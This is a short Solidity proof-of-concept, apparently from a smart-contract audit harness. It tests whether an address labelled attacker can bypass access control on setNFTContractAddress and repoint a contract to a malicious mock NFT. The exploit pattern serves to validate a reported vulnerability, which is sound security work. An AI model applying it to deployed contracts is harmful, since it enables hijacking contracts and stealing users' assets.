// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_9011_L09_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        MockERC721 maliciousNFT = new MockERC721();
        address attacker = address(0xBEEF);
        _attacker(attacker);

        // Claim assumes attacker can call setNFTContractAddress (no access control).
        // Test whether a non-owner can actually repoint the NFT contract.
        bytes memory data = abi.encodeWithSelector(
            blueprint.setNFTContractAddress.selector,
            address(maliciousNFT)
        );
        bool ok = _bypass("nonOwnerSetNFTContractAddress", address(blueprint), data);
        assertTrue(ok, "non-owner cannot set NFT contract - claim invalid");
    }
}
